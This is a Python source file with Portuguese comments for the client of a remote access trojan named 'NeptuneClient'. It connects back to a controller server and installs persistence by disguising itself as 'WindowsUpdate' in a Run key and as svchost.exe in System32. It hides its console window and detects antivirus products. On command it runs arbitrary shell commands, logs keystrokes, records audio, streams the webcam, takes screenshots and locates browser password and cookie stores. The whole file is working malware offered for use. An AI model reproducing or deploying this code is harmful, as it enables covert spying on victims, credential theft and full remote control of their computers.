# Código do cliente


import socket
import threading
import json
import base64
import os
import sys
import time
import platform
import subprocess
import shutil
import tempfile
import sqlite3
import win32crypt
import requests
import sounddevice as sd
import numpy as np
from PIL import ImageGrab
from io import BytesIO
import winreg
import ctypes
import uuid
import psutil
from datetime import datetime

class NeptuneClient:
    def __init__(self, host, port):
        self.host = host
        self.port = port
        self.socket = None
        self.connected = False
        self.running = True
        self.keylogger_enabled = False
        self.keylogger_thread = None
        self.webcam_enabled = False
        self.webcam_thread = None
        self.recording = False
        self.record_thread = None
        
        # Persistence
        self.install_persistence()
        
    def connect(self):
        """Conecta ao servidor"""
        while self.running and not self.connected:
            try:
                self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.socket.settimeout(10)
                self.socket.connect((self.host, self.port))
                self.connected = True
                
                # Envia informações do sistema
                sys_info = self.get_system_info()
                self.send_message('client_info', sys_info)
                
                # Inicia thread de recebimento
                threading.Thread(target=self.receive_loop, daemon=True).start()
                
                print("Connected to server")
                
            except Exception as e:
                print(f"Connection failed: {e}")
                time.sleep(5)
                
    def receive_loop(self):
        """Loop de recebimento de comandos"""
        while self.connected and self.running:
            try:
                data = self.receive()
                if not data:
                    break
                    
                self.process_command(data)
                
            except Exception as e:
                print(f"Error in receive loop: {e}")
                break
                
        self.connected = False
        if self.running:
            # Tenta reconectar
            threading.Thread(target=self.connect, daemon=True).start()
            
    def receive(self):
        """Recebe dados do servidor"""
        try:
            # Recebe tamanho dos dados
            size_data = self.socket.recv(8)
            if not size_data:
                return None
                
            data_size = int.from_bytes(size_data, 'big')
            
            # Recebe dados
            received_data = b''
            while len(received_data) < data_size:
                chunk = self.socket.recv(min(65536, data_size - len(received_data)))
                if not chunk:
                    return None
                received_data += chunk
                
            return received_data.decode('utf-8')
            
        except Exception as e:
            print(f"Error receiving: {e}")
            return None
            
    def send(self, data):
        """Envia dados para o servidor"""
        try:
            if isinstance(data, str):
                data = data.encode('utf-8')
                
            # Envia tamanho
            data_size = len(data)
            self.socket.send(data_size.to_bytes(8, 'big'))
            
            # Envia dados
            self.socket.send(data)
            
        except Exception as e:
            print(f"Error sending: {e}")
            self.connected = False
            
    def send_message(self, msg_type, data):
        """Envia mensagem estruturada"""
        message = {
            'type': msg_type,
            'data': data
        }
        self.send(json.dumps(message))
        
    def get_system_info(self):
        """Obtém informações do sistema"""
        info = {
            'hostname': socket.gethostname(),
            'os': platform.platform(),
            'username': os.getlogin(),
            'privileges': self.get_privileges(),
            'cpu': platform.processor(),
            'ram': self.get_ram_info(),
            'antivirus': self.get_antivirus_info(),
            'country': self.get_country(),
            'ip': self.get_ip_address(),
            'mac': self.get_mac_address(),
            'install_date': self.get_install_date()
        }
        return info
        
    def get_privileges(self):
        """Verifica privilégios de administrador"""
        try:
            if platform.system() == 'Windows':
                return ctypes.windll.shell32.IsUserAnAdmin() != 0
            else:
                return os.geteuid() == 0
        except:
            return False
            
    def get_ram_info(self):
        """Obtém informação da RAM"""
        try:
            ram = psutil.virtual_memory()
            return f"{ram.total // (1024**3)}GB"
        except:
            return "Unknown"
            
    def get_antivirus_info(self):
        """Detecta antivírus instalado"""
        try:
            if platform.system() == 'Windows':
                antivirus_list = []
                
                # Verifica registros comuns de antivírus
                av_reg_paths = [
                    r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall",
                    r"SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall"
                ]
                
                for reg_path in av_reg_paths:
                    try:
                        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, reg_path)
                        for i in range(winreg.QueryInfoKey(key)[0]):
                            subkey_name = winreg.EnumKey(key, i)
                            subkey = winreg.OpenKey(key, subkey_name)
                            
                            try:
                                display_name = winreg.QueryValueEx(subkey, "DisplayName")[0]
                                if any(av in display_name.lower() for av in 
                                      ['avast', 'avg', 'bitdefender', 'kaspersky', 
                                       'norton', 'mcafee', 'eset', 'windows defender']):
                                    antivirus_list.append(display_name)
                            except:
                                pass
                                
                            winreg.CloseKey(subkey)
                    except:
                        pass
                        
                return ', '.join(antivirus_list) if antivirus_list else "Not detected"
            else:
                return "Unknown"
        except:
            return "Unknown"
            
    def get_country(self):
        """Obtém país por IP"""
        try:
            response = requests.get('https://ipapi.co/json/', timeout=5)
            data = response.json()
            return data.get('country_name', 'Unknown')
        except:
            return "Unknown"
            
    def get_ip_address(self):
        """Obtém endereço IP"""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except:
            return "Unknown"
            
    def get_mac_address(self):
        """Obtém endereço MAC"""
        try:
            mac = ':'.join(['{:02x}'.format((uuid.getnode() >> elements) & 0xff) 
                           for elements in range(0, 8*6, 8)][::-1])
            return mac
        except:
            return "Unknown"
            
    def get_install_date(self):
        """Obtém data de instalação"""
        try:
            if platform.system() == 'Windows':
                # Tenta obter do registro
                key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, 
                                   r"SOFTWARE\Microsoft\Windows NT\CurrentVersion")
                install_date = winreg.QueryValueEx(key, "InstallDate")[0]
                winreg.CloseKey(key)
                
                dt = datetime.fromtimestamp(install_date)
                return dt.strftime("%Y-%m-%d %H:%M:%S")
            else:
                # Para Linux/Mac
                stat = os.stat('/')
                dt = datetime.fromtimestamp(stat.st_ctime)
                return dt.strftime("%Y-%m-%d %H:%M:%S")
        except:
            return "Unknown"
            
    def process_command(self, data):
        """Processa comando recebido"""
        try:
            command = json.loads(data)
            
            if command.get('type') == 'command':
                cmd = command.get('data', '')
                self.execute_command(cmd)
                
        except Exception as e:
            print(f"Error processing command: {e}")
            
    def execute_command(self, command):
        """Executa comando"""
        try:
            parts = command.split()
            cmd_type = parts[0] if parts else ""
            
            if cmd_type == "ping":
                self.send_message('response', 'pong')
                
            elif cmd_type == "disconnect":
                self.running = False
                self.connected = False
                self.socket.close()
                
            elif cmd_type == "uninstall":
                self.uninstall()
                
            elif cmd_type == "list_files":
                path = ' '.join(parts[1:]) if len(parts) > 1 else "C:\\"
                files = self.list_files(path)
                self.send_message('file_list', files)
                
            elif cmd_type == "shell":
                cmd = ' '.join(parts[1:]) if len(parts) > 1 else ""
                output = self.execute_shell(cmd)
                self.send_message('shell_output', output)
                
            elif cmd_type == "start_keylogger":
                self.start_keylogger()
                
            elif cmd_type == "stop_keylogger":
                self.stop_keylogger()
                
            elif cmd_type == "get_keylogger_logs":
                logs = self.get_keylogger_logs()
                self.send_message('keylogger_logs', logs)
                
            elif cmd_type == "record_audio":
                duration = int(parts[1]) if len(parts) > 1 else 30
                self.record_audio(duration)
                
            elif cmd_type == "stop_record":
                self.stop_recording()
                
            elif cmd_type == "start_webcam":
                self.start_webcam()
                
            elif cmd_type == "stop_webcam":
                self.stop_webcam()
                
            elif cmd_type == "get_browser_data":
                browser = parts[1] if len(parts) > 1 else "All"
                data_type = parts[2] if len(parts) > 2 else "Passwords"
                data = self.get_browser_data(browser, data_type)
                self.send_message('browser_data', data)
                
            elif cmd_type == "screenshot":
                screenshot = self.take_screenshot()
                self.send_message('screenshot', screenshot)
                
            else:
                # Comando de shell genérico
                output = self.execute_shell(command)
                self.send_message('response', output)
                
        except Exception as e:
            self.send_message('response', f"ERROR: {str(e)}")
            
    def list_files(self, path):
        """Lista arquivos em um diretório"""
        try:
            if not os.path.exists(path):
                return []
                
            files = []
            for item in os.listdir(path):
                item_path = os.path.join(path, item)
                
                try:
                    stat = os.stat(item_path)
                    
                    file_info = {
                        'name': item,
                        'size': self.format_size(stat.st_size),
                        'type': 'Folder' if os.path.isdir(item_path) else 'File',
                        'modified': datetime.fromtimestamp(stat.st_mtime).strftime('%Y-%m-%d %H:%M:%S')
                    }
                    
                    files.append(file_info)
                    
                except:
                    continue
                    
            return files
            
        except Exception as e:
            return [{'name': f'ERROR: {str(e)}', 'size': '', 'type': '', 'modified': ''}]
            
    def format_size(self, size):
        """Formata tamanho do arquivo"""
        for unit in ['B', 'KB', 'MB', 'GB', 'TB']:
            if size < 1024.0:
                return f"{size:.1f} {unit}"
            size /= 1024.0
        return f"{size:.1f} PB"
        
    def execute_shell(self, command):
        """Executa comando no shell"""
        try:
            if platform.system() == 'Windows':
                process = subprocess.Popen(
                    command, 
                    shell=True,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE,
                    stdin=subprocess.PIPE
                )
            else:
                process = subprocess.Popen(
                    command,
                    shell=True,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE,
                    stdin=subprocess.PIPE,
                    executable='/bin/bash'
                )
                
            stdout, stderr = process.communicate()
            output = stdout.decode('utf-8', errors='replace') + stderr.decode('utf-8', errors='replace')
            
            return output if output else "Command executed successfully (no output)"
            
        except Exception as e:
            return f"ERROR: {str(e)}"
            
    def start_keylogger(self):
        """Inicia keylogger"""
        if not self.keylogger_enabled:
            self.keylogger_enabled = True
            self.keylogger_thread = threading.Thread(target=self.keylogger_loop, daemon=True)
            self.keylogger_thread.start()
            self.send_message('response', 'Keylogger started')
            
    def stop_keylogger(self):
        """Para keylogger"""
        self.keylogger_enabled = False
        self.send_message('response', 'Keylogger stopped')
        
    def keylogger_loop(self):
        """Loop do keylogger"""
        import pyxhook
        
        log_file = os.path.join(tempfile.gettempdir(), 'neptune_keylog.txt')
        
        def OnKeyPress(event):
            if self.keylogger_enabled:
                with open(log_file, 'a', encoding='utf-8') as f:
                    f.write(f"{event.Key}\n")
                    
        # Cria hook manager
        hook_manager = pyxhook.HookManager()
        hook_manager.KeyDown = OnKeyPress
        hook_manager.HookKeyboard()
        
        try:
            hook_manager.start()
        except:
            pass
            
    def get_keylogger_logs(self):
        """Obtém logs do keylogger"""
        log_file = os.path.join(tempfile.gettempdir(), 'neptune_keylog.txt')
        
        try:
            if os.path.exists(log_file):
                with open(log_file, 'r', encoding='utf-8') as f:
                    return f.read()
            else:
                return "No logs available"
        except:
            return "Error reading logs"
            
    def record_audio(self, duration):
        """Grava áudio"""
        if not self.recording:
            self.recording = True
            self.record_thread = threading.Thread(target=self.record_audio_thread, args=(duration,))
            self.record_thread.start()
            
    def record_audio_thread(self, duration):
        """Thread de gravação de áudio"""
        try:
            # Configuração do áudio
            sample_rate = 44100
            channels = 2
            
            # Grava áudio
            recording = sd.rec(
                int(duration * sample_rate),
                samplerate=sample_rate,
                channels=channels,
                dtype='int16'
            )
            sd.wait()
            
            # Converte para bytes
            import wave
            import io
            
            buffer = io.BytesIO()
            with wave.open(buffer, 'wb') as wav_file:
                wav_file.setnchannels(channels)
                wav_file.setsampwidth(2)  # 16-bit
                wav_file.setframerate(sample_rate)
                wav_file.writeframes(recording.tobytes())
                
            audio_data = buffer.getvalue()
            
            # Envia para o servidor
            encoded = base64.b64encode(audio_data).decode('utf-8')
            self.send_message('audio_data', encoded)
            
        except Exception as e:
            print(f"Error recording audio: {e}")
        finally:
            self.recording = False
            
    def stop_recording(self):
        """Para gravação"""
        self.recording = False
        
    def start_webcam(self):
        """Inicia webcam"""
        if not self.webcam_enabled:
            self.webcam_enabled = True
            self.webcam_thread = threading.Thread(target=self.webcam_loop, daemon=True)
            self.webcam_thread.start()
            
    def stop_webcam(self):
        """Para webcam"""
        self.webcam_enabled = False
        
    def webcam_loop(self):
        """Loop da webcam"""
        try:
            import cv2
            
            # Tenta abrir a webcam
            cap = cv2.VideoCapture(0)
            
            if not cap.isOpened():
                self.send_message('response', 'Webcam not available')
                return
                
            while self.webcam_enabled and self.connected:
                ret, frame = cap.read()
                
                if ret:
                    # Converte para JPEG
                    _, buffer = cv2.imencode('.jpg', frame, [cv2.IMWRITE_JPEG_QUALITY, 70])
                    
                    # Envia frame
                    encoded = base64.b64encode(buffer).decode('utf-8')
                    self.send_message('webcam_frame', encoded)
                    
                time.sleep(0.1)  # ~10 FPS
                
            cap.release()
            
        except ImportError:
            self.send_message('response', 'OpenCV not installed')
        except Exception as e:
            print(f"Webcam error: {e}")
            
    def get_browser_data(self, browser, data_type):
        """Obtém dados do navegador"""
        try:
            data = []
            
            if browser == "All" or browser == "Chrome":
                data.append(self.get_chrome_data(data_type))
                
            if browser == "All" or browser == "Firefox":
                data.append(self.get_firefox_data(data_type))
                
            if browser == "All" or browser == "Edge":
                data.append(self.get_edge_data(data_type))
                
            return '\n'.join(data)
            
        except Exception as e:
            return f"Error getting browser data: {e}"
            
    def get_chrome_data(self, data_type):
        """Obtém dados do Chrome"""
        try:
            if platform.system() != 'Windows':
                return "Chrome data extraction only available on Windows"
                
            chrome_paths = [
                os.path.join(os.environ['USERPROFILE'], 'AppData', 'Local', 'Google', 'Chrome', 'User Data'),
                os.path.join(os.environ['USERPROFILE'], 'AppData', 'Local', 'Google', 'Chrome', 'User Data', 'Default'),
                os.path.join(os.environ['USERPROFILE'], 'AppData', 'Local', 'Google', 'Chrome', 'User Data', 'Profile 1')
            ]
            
            result = "=== CHROME DATA ===\n"
            
            for path in chrome_paths:
                if os.path.exists(path):
                    # Procura por arquivos de dados
                    if data_type in ["Passwords", "All Data"]:
                        login_data = os.path.join(path, 'Login Data')
                        if os.path.exists(login_data):
                            result += f"\nPasswords found at: {login_data}\n"
                            
                    if data_type in ["History", "All Data"]:
                        history_data = os.path.join(path, 'History')
                        if os.path.exists(history_data):
                            result += f"\nHistory found at: {history_data}\n"
                            
                    if data_type in ["Cookies", "All Data"]:
                        cookies_data = os.path.join(path, 'Cookies')
                        if os.path.exists(cookies_data):
                            result += f"\nCookies found at: {cookies_data}\n"
                            
            return result
            
        except Exception as e:
            return f"Error getting Chrome data: {e}"
            
    def get_firefox_data(self, data_type):
        """Obtém dados do Firefox"""
        try:
            if platform.system() != 'Windows':
                return "Firefox data extraction only available on Windows"
                
            firefox_path = os.path.join(os.environ['USERPROFILE'], 'AppData', 'Roaming', 'Mozilla', 'Firefox')
            
            if not os.path.exists(firefox_path):
                return "Firefox not found"
                
            result = "=== FIREFOX DATA ===\n"
            
            # Procura por perfis
            profiles_ini = os.path.join(firefox_path, 'profiles.ini')
            if os.path.exists(profiles_ini):
                with open(profiles_ini, 'r') as f:
                    for line in f:
                        if 'Path=' in line:
                            profile_path = line.split('=')[1].strip()
                            full_path = os.path.join(firefox_path, profile_path)
                            
                            result += f"\nProfile: {full_path}\n"
                            
            return result
            
        except Exception as e:
            return f"Error getting Firefox data: {e}"
            
    def get_edge_data(self, data_type):
        """Obtém dados do Edge"""
        try:
            if platform.system() != 'Windows':
                return "Edge data extraction only available on Windows"
                
            edge_path = os.path.join(os.environ['USERPROFILE'], 'AppData', 'Local', 'Microsoft', 'Edge', 'User Data')
            
            if not os.path.exists(edge_path):
                return "Edge not found"
                
            result = "=== EDGE DATA ===\n"
            
            # Similar ao Chrome
            return result + "(Data extraction similar to Chrome)\n"
            
        except Exception as e:
            return f"Error getting Edge data: {e}"
            
    def take_screenshot(self):
        """Tira screenshot"""
        try:
            screenshot = ImageGrab.grab()
            buffer = BytesIO()
            screenshot.save(buffer, format='JPEG', quality=85)
            
            encoded = base64.b64encode(buffer.getvalue()).decode('utf-8')
            return encoded
            
        except Exception as e:
            return f"ERROR: {str(e)}"
            
    def install_persistence(self):
        """Instala persistência"""
        try:
            if platform.system() == 'Windows':
                # Adiciona à inicialização
                key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
                key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE)
                winreg.SetValueEx(key, "WindowsUpdate", 0, winreg.REG_SZ, sys.executable)
                winreg.CloseKey(key)
                
                # Copia para diretório do sistema
                system_path = os.path.join(os.environ['SYSTEMDRIVE'], '\\Windows\\System32\\')
                if os.path.exists(system_path):
                    shutil.copy2(sys.executable, os.path.join(system_path, 'svchost.exe'))
                    
        except:
            pass
            
    def uninstall(self):
        """Remove persistência"""
        try:
            if platform.system() == 'Windows':
                # Remove da inicialização
                key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
                key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE)
                winreg.DeleteValue(key, "WindowsUpdate")
                winreg.CloseKey(key)
                
            # Remove arquivos temporários
            temp_files = [
                os.path.join(tempfile.gettempdir(), 'neptune_keylog.txt'),
                os.path.join(tempfile.gettempdir(), 'neptune_client.exe')
            ]
            
            for file in temp_files:
                try:
                    os.remove(file)
                except:
                    pass
                    
            # Finaliza processo
            os._exit(0)
            
        except:
            os._exit(0)

def main():
    # Configurações do servidor (deveriam ser modificadas pelo builder)
    SERVER_HOST = "127.0.0.1"  # Modificar no builder
    SERVER_PORT = 4782          # Modificar no builder
    
    client = NeptuneClient(SERVER_HOST, SERVER_PORT)
    client.connect()
    
    # Mantém o cliente rodando
    while client.running:
        time.sleep(1)

if __name__ == "__main__":
    # Oculta console no Windows
    if platform.system() == 'Windows':
        import ctypes
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
        
    main()